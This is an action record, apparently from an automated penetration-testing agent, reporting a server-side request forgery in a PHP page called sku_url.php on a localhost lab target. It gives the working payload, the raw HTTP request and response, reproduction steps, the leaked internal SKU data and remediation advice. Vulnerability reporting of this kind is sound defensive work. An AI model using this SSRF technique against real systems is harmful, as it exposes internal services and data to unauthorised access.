# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"cybersecurity-risk","directly_call_tool_params":{"evidence":"url=http://127.0.0.1:4455/sku_transfer → 200，响应 \"Fetched SKU Model\" 区块内回显 {\"status\":\"success\",\"data\":[{\"sku\":\"TRF123\",...}]}；url=http://127.0.0.1:4455/ 回显后端 BETA 接口文档。","parameter":"url","payload":"http://127.0.0.1:4455/sku_transfer","reproduction":"1) 向 http://127.0.0.1:8081/sku_url.php 发送 POST，Content-Type: application/x-www-form-urlencoded，body 为 url=http://127.0.0.1:4455/sku_transfer；2) 响应 200，正文 \"Fetched SKU Model\" div 内原样回显后端 JSON；3) 将 url 改为 http://127.0.0.1:4455/ 得到后端自述文档，改为 /sku_validation 得到校验数据，证明目标地址完全由请求方控制。","request":"POST /sku_url.php HTTP/1.1\r\nHost: 127.0.0.1:8081\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 48\r\n\r\nurl=http%3A%2F%2F127.0.0.1%3A4455%2Fsku_transfer","response":"HTTP/1.1 200 OK\r\nServer: Apache/2.4.56 (Debian)\r\nX-Powered-By: PHP/8.0.30\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 795\r\n\r\n... \u003ch2\u003eFetched SKU Model\u003c/h2\u003e\u003cdiv\u003e{\"status\":\"success\",\"data\":[{\"sku\":\"TRF123\",\"description\":\"Transferred Item 1\",\"quantity\":97},{\"sku\":\"TRF456\",\"description\":\"Transferred Item 2\",\"quantity\":21},{\"sku\":\"TRF789\",\"description\":\"Transferred Item 3\",\"quantity\":85}]}\u003c/div\u003e","severity":"high","solution":"对 url 参数实施严格服务端校验：仅允许白名单主机与协议（如 https 且限定可信域名），解析后校验目标 IP 不属于内网/环回/链路本地地址并禁止重定向跟随；如需访问内部服务，应通过后端固定映射而非用户可控 URL；同时移除页面对客户端 IP 与后端地址的回显。","summary":"sku_url.php 的 url 参数未做目标白名单或内网地址校验，服务端会按用户提供的 URL 发起请求并把响应体原样回显给未认证用户，构成 SSRF。已借此读取仅监听在 127.0.0.1:4455 的内部 SKU Model Service：/ 泄露接口文档，/sku_transfer 泄露 transfer 数据，/sku_validation 泄露校验结果，可进一步枚举内网服务与端口。","target":"http://127.0.0.1:8081/sku_url.php","title":"sku_url.php url 参数服务端请求伪造（SSRF）/ Server-Side Request Forgery in sku_url.php","type":"ssrf"},"identifier":"report_ssrf"}
```

